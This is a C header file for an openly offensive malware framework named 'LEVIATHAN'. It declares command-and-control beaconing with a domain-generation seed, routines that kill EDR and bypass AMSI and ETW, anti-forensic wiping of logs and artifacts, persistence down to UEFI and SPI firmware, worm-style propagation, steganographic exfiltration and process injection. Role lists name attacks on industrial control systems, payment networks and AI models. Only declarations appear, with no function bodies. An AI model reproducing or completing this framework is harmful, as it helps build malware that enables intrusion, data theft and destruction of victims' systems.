/*
 * LEVIATHAN v3.0 "APOCALYPSE" — MAIN HEADER
 * Post-quantum. Multi-protocol. Pure C.
 */

#ifndef LEVIATHAN_H
#define LEVIATHAN_H

#define _GNU_SOURCE

#include <string.h>
#include <stdlib.h>
#include <stdio.h>
#include <stdint.h>
#include <time.h>
#include <math.h>

#ifdef _WIN32
  #include <winsock2.h>
  #include <ws2tcpip.h>
  #include <windows.h>
  #include <winternl.h>
  #include <intrin.h>
  #include <shlobj.h>
  #include <psapi.h>
  #include <tlhelp32.h>
  #include <winhttp.h>
  #include <sys/timeb.h>
  #pragma comment(lib, "ws2_32.lib")
  #pragma comment(lib, "ntdll.lib")
  #pragma comment(lib, "advapi32.lib")
#else
  /* Linux/macOS platform shim — see platform.h / platform/linux.c */
  #include <sys/types.h>
  #include <sys/socket.h>
  #include <netinet/in.h>
  #include <arpa/inet.h>
  #include <unistd.h>
  #include <sys/time.h>
#endif

/* libsodium is used on both platforms for crypto size constants and RNG. */
#include <sodium.h>

#ifndef _WIN32
/* Windows socket handle is a typedef; on POSIX it's an int fd. Provide a
   compatibility alias so callers that use the SOCKET name still compile. */
typedef int SOCKET;
#define INVALID_SOCKET (-1)
#define SOCKET_ERROR   (-1)
#endif

/* ═══════ BASE TYPES ═══════ */
typedef unsigned char       u8;
typedef unsigned short      u16;
typedef unsigned int        u32;
typedef unsigned long long  u64;
typedef signed char         i8;
typedef signed short        i16;
typedef signed int          i32;
typedef signed long long    i64;

/* ═══════ CONSTANTS ═══════ */
#define LV_VERSION          "3.0.0-APOCALYPSE"
#define LV_MAX_MODULES      256
#define LV_MAX_PEERS        512
#define LV_CACHE_TIMEOUT    86400
#define LV_BEACON_INTERVAL  300000
#define LV_DGA_SEED         0x4C5600FF1337DEADULL
#define LV_C2_PORT          443
#define LV_MAX_PAYLOAD      0x100000
#define LV_MAGIC            0x1E1F1A2Au     /* state-canary (teensy.c)        */

/* ═══════ CRYPTO SIZES ════════════════════════════════════════════════════════
 * Honest crypto: backed by libsodium. The legacy "Kyber/Dilithium/SPHINCS+"
 * names below are kept ONLY as API surface for existing callers; their
 * implementations are libsodium (crypto_kx / crypto_sign_ed25519 / secretbox).
 * See core/crypto.c and THREAT_MODEL.md. Not post-quantum — see status table.
 * ═══════════════════════════════════════════════════════════════════════════ */
#define KYBER_PUBLICKEYBYTES    crypto_kx_PUBLICKEYBYTES   /* 32  */
#define KYBER_SECRETKEYBYTES    crypto_kx_SECRETKEYBYTES   /* 32  */
#define KYBER_CIPHERTEXTBYTES   crypto_kx_SESSIONKEYBYTES  /* 32  */
#define KYBER_SSBYTES           crypto_kx_SESSIONKEYBYTES  /* 32  */

#define DILITHIUM_PUBLICKEYBYTES  crypto_sign_PUBLICKEYBYTES  /* 32  */
#define DILITHIUM_SECRETKEYBYTES  crypto_sign_SECRETKEYBYTES /* 64  */
#define DILITHIUM_SIGBYTES        crypto_sign_BYTES         /* 64  */
#define DILITHIUM_K                 8
#define DILITHIUM_L                 7

#define SPHINCS_PUBLICKEYBYTES   crypto_sign_PUBLICKEYBYTES  /* 32  */
#define SPHINCS_SECRETKEYBYTES   crypto_sign_SECRETKEYBYTES  /* 64  */
#define SPHINCS_SIGBYTES         crypto_sign_BYTES          /* 64  */

#define SHA3_256_BYTES              32
#define SHA3_512_BYTES              64
#define SHAKE256_RATE              136
#define SHA3_STATE_BYTES           200

/* ═══════ NETWORK PROTOCOLS ═══════ */
typedef enum {
    PROTO_NYM = 0,
    PROTO_LOKINET,
    PROTO_VEILID,
    PROTO_GNUNET,
    PROTO_WEBRTC,
    PROTO_I2P,
    PROTO_FREENET,
    PROTO_BRIAR,
    PROTO_CWTCH,
    PROTO_WIREGUARD,
    PROTO_SIGNAL,
    PROTO_WEBSOCKET,
    PROTO_GRPC,
    PROTO_QUIC,
    PROTO_IPFS,
    PROTO_MATRIX,
    PROTO_TELEGRAM,
    PROTO_DEADDROP,
    PROTO_COUNT
} Protocol;

/* ═══════ OPERATIONAL MODES ═══════ */
typedef enum {
    MODE_PASSIVE = 0,
    MODE_ACTIVE,
    MODE_AGGRESSIVE,
    MODE_STEALTH,
    MODE_DESTRUCTION
} OpMode;

/* ═══════ ROLES ═══════
 * Order MUST be kept in sync with the static descriptor table in
 * roles/roles_main.c. New roles append to the end before ROLE_COUNT.
 */
typedef enum {
    /* ─── Tier 1  COMMAND (5) ─────────────────────────────────── */
    ROLE_ARCHITECT = 0,
    ROLE_OVERMIND,
    ROLE_STRATEGIST,
    ROLE_THINKER,
    ROLE_BUILDER,

    /* ─── Tier 2  DEFENSE (5) ────────────────────────────────── */
    ROLE_GUARDIAN,
    ROLE_SENTINEL,
    ROLE_DEFENSE_ANALYST,
    ROLE_SELF_HEAL,
    ROLE_CRITIC,

    /* ─── Tier 3  OFFENSE (5) ────────────────────────────────── */
    ROLE_OCCUPIER,
    ROLE_SCOUT,
    ROLE_ZERODAY,
    ROLE_DARKNET_C2,
    ROLE_MINUTEMAN,

    /* ─── Tier 4  INNOVATION (6) ─────────────────────────────── */
    ROLE_INNOVATOR,
    ROLE_CREATOR,
    ROLE_EVOLUTION,
    ROLE_VIBEWARE,
    ROLE_FABA,
    ROLE_ACODA,

    /* ─── Tier 5  SWARM (6) ──────────────────────────────────── */
    ROLE_SWARM_GOSSIP,
    ROLE_COGNITIVE,
    ROLE_ECHO,
    ROLE_MCP_SERVER,
    ROLE_CLOUD_STORMER,
    ROLE_MULTI_ARCH,

    /* ─── Tier 6  HARDWARE/FW (6) ───────────────────────────── */
    ROLE_BMC_GHOUL,        /* BMC/IPMI SPI persistence                 */
    ROLE_DMA_RAIDER,      /* PCIe DMA memory peeling                  */
    ROLE_UEFI_PHANTOM,    /* UEFI DXE persistence                     */
    ROLE_JTAG_CREEPER,    /* JTAG boundary-scan abuse                */
    ROLE_SIDE_LEAK,        /* power/EM/acoustic side-channel capture  */
    ROLE_FIRMWARE_WHISPER, /* SPI flash microcode tampering            */

    /* ─── Tier 7  CLOUD/K8S (6) ──────────────────────────────── */
    ROLE_CONTAINER_ESCAPE,
    ROLE_IAM_PRIVESC,
    ROLE_SERVERLESS_HIJACK,
    ROLE_SAAS_TOKENTHIEF,
    ROLE_KUBE_RAIDER,
    ROLE_TERRAFORM_SABOTEUR,

    /* ─── Tier 8  ECONOMIC (5) ───────────────────────────────── */
    ROLE_FRAUD_WEAVER,
    ROLE_LEDGER_DRIFT,
    ROLE_MARKET_TELEMETRY,
    ROLE_SWIFT_SNIFFER,
    ROLE_KHRPAYROLL,

    /* ─── Tier 9  MEMETIC (5) ────────────────────────────────── */
    ROLE_NARRATIVE_WARFARE,
    ROLE_DISCOURSE_INJECTOR,
    ROLE_VIRAL_TEMPLATE,
    ROLE_MEMETIC_MUTATOR,
    ROLE_INFLUENCE_MATRIX,

    /* ─── Tier 10 AI/ML WARFARE (6) ──────────────────────────── */
    ROLE_MODEL_POISONER,
    ROLE_PROMPT_INJECTOR,
    ROLE_REWARD_HACKER,
    ROLE_MODEL_EXFIL,
    ROLE_FEDERATED_SYBIL,
    ROLE_TRAINING_DATA_RAIDER,

    /* ─── Tier 11 OT/ICS/SCADA (6) ───────────────────────────── */
    ROLE_MODBUS_STOMP,
    ROLE_PLC_FLASH_FORGE,
    ROLE_HMI_SPOOFER,
    ROLE_DNP3_HIJACK,
    ROLE_S7_PROFINET_THIEF,
    ROLE_ICS_RECONNAISSANCE,

    /* ─── Tier 12 QUANTUM/EXOTIC (5) ─────────────────────────── */
    ROLE_PQC_DOWNGRADE,
    ROLE_LATTICE_PROBE,
    ROLE_QRNG_BIAS,
    ROLE_QKD_EAVESDROP,
    ROLE_SUBSTRING_ORACLE,

    /* ─── Tier 13 SPECIAL (original shorts + 3 new) (12) ────── */
    ROLE_DEVOURER,
    ROLE_UPDATER,
    ROLE_HUNTER,
    ROLE_PROPHET,
    ROLE_MORPH,
    ROLE_LULLABY,
    ROLE_ARITHMETICIAN,
    ROLE_EIDOLON,
    ROLE_GOLIATH,
    ROLE_NECROMANCER,      /* dead-peer revival                        */
    ROLE_HYDRA,            /* multi-head persistence mutation          */
    ROLE_BEHEMOTH,         /* heavy-defense rollback for hard teardown */

    /* Sentinels */
    ROLE_DYNAMIC_BASE = 0x10000,    /* dynamic-registration ID starts here */
    ROLE_INVALID      = 0xFFFFFFFFu,
    ROLE_COUNT        = ROLE_BEHEMOTH + 1
} Role;

/* ═══════ CRYPTO CONTEXTS ═══════ */
typedef struct {
    u8 pub[KYBER_PUBLICKEYBYTES];
    u8 sec[KYBER_SECRETKEYBYTES];
    u8 ss[KYBER_SSBYTES];
    u8 ct[KYBER_CIPHERTEXTBYTES];
    int initialized;
} Kyber1024_Ctx;

typedef struct {
    u8 pub[DILITHIUM_PUBLICKEYBYTES];
    u8 sec[DILITHIUM_SECRETKEYBYTES];
    int initialized;
} Dilithium5_Ctx;

typedef struct {
    u8 pub[SPHINCS_PUBLICKEYBYTES];
    u8 sec[SPHINCS_SECRETKEYBYTES];
    int initialized;
} Sphincs_Ctx;

typedef struct {
    u64 state[25];
    u8  buf[SHA3_STATE_BYTES];
    u32 buf_pos;
    u32 rate;
} Keccak_Ctx;

typedef struct {
    Kyber1024_Ctx   kyber;
    Dilithium5_Ctx  dilithium;
    Sphincs_Ctx     sphincs;
    u8              session_key[32];
    u8              session_nonce[12];
    int             session_active;
} LVCrypto;

/* ═══════ MODULE ═══════ */
typedef struct module_t {
    u8  id[32];
    u8  *code;
    u32 size;
    void *entry;
    u64 load_time;
    u64 last_used;
    u32 use_count;
    int loaded;
    int type;
    struct module_t *next;
} Module;

/* ═══════ PEER ═══════ */
typedef struct {
    u8  id[32];
    u8  pub_key[KYBER_PUBLICKEYBYTES];
    u8  session_key[KYBER_SSBYTES];
    u64 last_seen;
    Protocol proto;
    int  priority;
    float reliability;
    u32  latency_ms;
} Peer;

/* ═══════ C2 MESSAGE ═══════ */
typedef struct {
    u8  id[16];
    u8  cmd;
    u8  *data;
    u32 data_len;
    u64 timestamp;
    u8  signature[DILITHIUM_SIGBYTES];
} C2Message;

/* ═══════ GLOBAL STATE ═══════ */
typedef struct {
    /* Environmental posture */
    int     is_debugged;
    int     is_vm;
    int     is_sandbox;
    int     is_sandboxed;          /* secondary sandbox verdict — iOS/macOS Mach */
    int     is_edr_present;
    int     is_hypervisor;

    /* Strategic posture */
    float   threat_level;          /* 0..1, blended AI + raw signals            */
    float   opsec_level;           /* 1 - threat_level (cached for readers)      */
    float   ai_confidence;         /* emergent self-model, -1..1                 */
    OpMode  mode;
    Role    role;                  /* current assigned role identity            */

    /* Identity */
    u32     node_id;
    u8      node_id_bytes[16];      /* KAD-distance friendly node id bytes        */
    u8      master_key[KYBER_SSBYTES];
    u64     entropy_pool[8];
    u64     boot_time;
    u64     last_beacon;
    u32     tick_count;             /* master tick counter (every loop pass)      */
    u32     activation_count;      /* # of times the seed has been activated    */
    u64     exfiltrated_bytes;     /* running total of exfiltrated payload       */

    /* Module inventory */
    Module  *modules[LV_MAX_MODULES];
    u32     module_count;
    u32     mod_count;             /* technique-catalog counter (builder churn)  */

    /* Peer mesh */
    Peer    peers[LV_MAX_PEERS];
    u32     peer_count;

    /* Network */
    char    dga_domain[64];
    u32     infection_count;
    u32     beacon_count;
    u32     cmd_count;

    /* Crypto */
    LVCrypto crypto;

    /* Integrity & versioning */
    u32     magic;                 /* LV_MAGIC = 0x1E1F1A2A — anti-tamper canary */
    u32     checksum;              /* rolling state checksum                       */
    u32     version;               /* payload version tag                          */

    /* AI subsystems */
    void    *llm_ctx;
    void    *rl_agent;
    void    *anomaly_detector;
} GlobalState;

extern GlobalState g_state;
extern LVCrypto g_crypto;

/* ═══════ CORE ═══════ */
void    lv_init(void);
void    lv_main_loop(void);
int     lv_anti_debug(void);
int     lv_anti_vm(void);
int     lv_anti_sandbox(void);
int     lv_anti_hypervisor(void);
void    lv_self_destruct(void);
void    lv_entropy_init(void);
u64     lv_get_entropy(void);
int     lv_env_key_check(void);

/* ═══════ POST-QUANTUM CRYPTO ═══════ */
void    kyber1024_keygen(u8 *pk, u8 *sk);
void    kyber1024_encaps(u8 *ct, u8 *ss, const u8 *pk);
void    kyber1024_decaps(u8 *ss, const u8 *ct, const u8 *sk);
void    dilithium5_keygen(u8 *pk, u8 *sk);
void    dilithium5_sign(u8 *sig, u32 *siglen, const u8 *msg, u32 msglen, const u8 *sk);
int     dilithium5_verify(const u8 *sig, u32 siglen, const u8 *msg, u32 msglen, const u8 *pk);
void    sphincs_keygen(u8 *pk, u8 *sk);
void    sphincs_sign(u8 *sig, u32 *siglen, const u8 *msg, u32 msglen, const u8 *sk);
int     sphincs_verify(const u8 *sig, u32 siglen, const u8 *msg, u32 msglen, const u8 *pk);
void    sha3_256(u8 *in, u32 len, u8 *out);
void    sha3_512(u8 *in, u32 len, u8 *out);
void    shake256_absorb(Keccak_Ctx *ctx, u8 *in, u32 len);
void    shake256_squeeze(Keccak_Ctx *ctx, u8 *out, u32 len);
void    keccak_init(Keccak_Ctx *ctx, u32 rate);
void    keccak_absorb(Keccak_Ctx *ctx, u8 *in, u32 len);
void    keccak_squeeze(Keccak_Ctx *ctx, u8 *out, u32 len);
void    keccak_f1600(u64 state[25]);
void    lv_crypto_init(void);
void    lv_crypto_generate_keys(void);
void    lv_crypto_encrypt(u8 *plain, u32 len, u8 *cipher, u32 *clen);
int     lv_crypto_decrypt(u8 *cipher, u32 clen, u8 *plain, u32 *plen);
void    lv_crypto_sign(u8 *msg, u32 len, u8 *sig, u32 *siglen);
int     lv_crypto_verify(u8 *msg, u32 len, u8 *sig, u32 siglen);
void    lv_crypto_hash(u8 *in, u32 len, u8 *out);
void    lv_crypto_random(u8 *out, u32 len);
void    lv_crypto_session_start(void);
void    lv_crypto_session_end(void);
int     ct_memcmp(const u8 *a, const u8 *b, u32 len);

/* ═══════ NTT ═══════ */
void    ntt_forward(i16 *a);
void    ntt_inverse(i16 *a);

/* ═══════ STEALTH ═══════ */
void    lv_stealth_init(void);
void    lv_bypass_etw(void);
void    lv_bypass_amsi(void);
void    lv_kill_edr(void);
void    lv_dll_unhook(void);
void    lv_pe_spoof(void);
void    lv_stack_spoof(void);
void    lv_heap_encrypt(void);

/* ═══════ MEMORY FORENSICS ═══════ */
void    mf_encrypt_memory(void);
void    mf_spoof_peb(void);
void    mf_hide_dlls(void);
void    mf_spoof_vad(void);
void    mf_clear_working_set(void);
void    mf_hide_handles(void);

/* ═══════ ANTI-FORENSICS ═══════ */
void    af_clean_usn(void);
void    af_clean_prefetch(void);
void    af_clean_events(void);
void    af_clean_shimcache(void);
void    af_clean_amcache(void);
void    af_clean_srum(void);
void    af_clean_bam(void);
void    af_clean_shellbags(void);
void    af_clean_jumplists(void);
void    af_clean_thumbs(void);
void    af_clean_dns(void);
void    af_clean_arp(void);
void    af_clean_rdp(void);
void    af_clean_putty(void);
void    af_clean_browsers(void);
void    af_clean_pagefile(void);
void    af_wipe_free(void);
void    af_run_all(void);

/* ═══════ NETWORK ═══════ */
void    lv_net_init(void);
void    lv_net_shutdown(void);
void    lv_dga_generate(char *domain, u32 max_len);
int     lv_c2_send(u8 *data, u32 len);
int     lv_c2_recv(u8 **data, u32 *len);
void    lv_beacon(void);
int     lv_connect_protocol(Protocol proto, u8 *data, u32 len);
void    lv_peer_discover(void);
void    lv_swarm_gossip(u8 *data, u32 len);

/* ═══════ PERSISTENCE ═══════ */
void    lv_persist_all(void);
void    lv_persist_windows_registry(void);
void    lv_persist_windows_service(void);
void    lv_persist_windows_wmi(void);
void    lv_persist_windows_bits(void);
void    lv_persist_windows_schtasks(void);
void    lv_persist_linux_systemd(void);
void    lv_persist_linux_cron(void);
void    lv_persist_linux_ld_preload(void);
void    lv_persist_linux_lkm(void);
void    lv_persist_macos_launchd(void);
void    lv_persist_kubernetes(void);
void    lv_persist_ssh_keys(void);
void    lv_persist_uefi_dxe(void);
void    lv_persist_firmware_spi(void);

/* ═══════ DEVOURER ═══════ */
void    lv_devourer_init(void);
void    lv_devourer_scan(void);
void    lv_devourer_infect(u8 *target, u32 target_len);
void    lv_devourer_run_all_vectors(void);

/* ═══════ PROPAGATION ═══════ */
void    lv_propagation_run_all(void);
void    lv_prop_wifi(void);
void    lv_prop_bluetooth(void);
void    lv_prop_nfc(void);
void    lv_prop_smb(void);
void    lv_prop_upnp(void);
void    lv_prop_mdns(void);
void    lv_prop_dhcp(void);
void    lv_prop_dns_rebind(void);
void    lv_prop_container_escape(void);
void    lv_prop_supply_chain(void);
void    lv_prop_cicd(void);

/* ═══════ STEGO ═══════ */
void    lv_stego_send(u8 *data, u32 len, int channel);
void    lv_stego_dns_txt(u8 *data, u32 len);
void    lv_stego_http_headers(u8 *data, u32 len);
void    lv_stego_icmp(u8 *data, u32 len);
void    lv_stego_image(u8 *data, u32 len);
void    lv_stego_video(u8 *data, u32 len);
void    lv_stego_tcp_timing(u8 *data, u32 len);

/* ═══════ EVADE ═══════ */
void    lv_evade_init(void);
void    lv_evade_syscall_obfuscate(void);
void    lv_evade_edr_specific(void);
void    lv_evade_callstack_spoof(void (*target)(void));
void    lv_evade_metamorphic_run(void);
void    lv_evade_hypervisor(void);

/* ═══════ AI ═══════ */
void    lv_ai_init(void);
void    lv_ai_llm_infer(u8 *input, u32 input_len, float *output, u32 output_len);
int     lv_ai_rl_choose_action(void);
void    lv_ai_rl_learn(int action, float reward, int next_state);
float   lv_ai_anomaly_check(float *features);
void    lv_ai_anomaly_update(float *features);
void    lv_ai_nlp_parse_log(u8 *log_data, u32 log_len);
void    lv_ai_self_heal_check(void);
void    lv_ai_transformer(float *in, float *out, u32 seq_len, u32 dim);
void    lv_ai_gan_train(float *real, float *fake);

/* ═══════ ROLES ═══════ */
void    lv_roles_init(void);
void    lv_role_architect(void);
void    lv_role_overmind(void);
void    lv_role_guardian(void);
void    lv_role_occupier(void);
void    lv_role_innovator(void);
void    lv_role_sentinel(void);
void    lv_role_echo(void);
void    lv_role_scout(void);
void    lv_role_zeroday(void);
void    lv_role_evolution(void);
void    lv_role_cognitive(void);
void    lv_role_swarm_gossip(void);

/* ═══════ BUILDER ═══════ */
void    lv_builder_flash_create(void);
void    lv_builder_seed_assemble(void);
void    lv_builder_metamorphic_mutate(u8 *code, u32 size);
u8*     lv_builder_polyglot_generate(u32 *out_size);

/* ═══════ CROSS-PLATFORM ═══════ */
void    xp_deploy_payload(void);

/* ═══════ FILELESS ═══════ */
void    fl_registry_exec(void);
void    fl_com_exec(void);
void    fl_regsvr32_exec(void);
void    fl_rundll32_exec(void);
void    fl_wmi_exec(void);

/* ═══════ LOTL ═══════ */
void    lotl_bits_download(const char *url, const char *local_path);
int     lotl_http_download(const char *url, u8 **data, u32 *size);
void    lotl_wmi_exec(const wchar_t *command);
void    lotl_create_service(const char *name, const char *path);
void    lotl_create_task(const wchar_t *name, const wchar_t *command);
void    lotl_run_all(void);

/* ═══════ INJECTION ═══════ */
void    inj_process_hollowing(u8 *payload, u32 size);
void    inj_doppelganging(u8 *payload, u32 size);

/* ═══════ UTILITY MACROS ═══════ */
#define LV_ZERO_MEM(p, s)   SecureZeroMemory(p, s)
#define LV_HASH_SIZE        SHA3_512_BYTES
#define LV_ASSERT(x)        if(!(x)) { lv_self_destruct(); }
#define lv_hash             sha3_512
#define lv_random           lv_crypto_random
#define lv_encrypt_data     lv_crypto_encrypt
#define lv_decrypt_data     lv_crypto_decrypt

static inline int lv_constant_time_compare(const u8 *a, const u8 *b, u32 len) {
    u8 diff = 0;
    for (u32 i = 0; i < len; i++) diff |= a[i] ^ b[i];
    return diff == 0;
}

#endif /* LEVIATHAN_H */
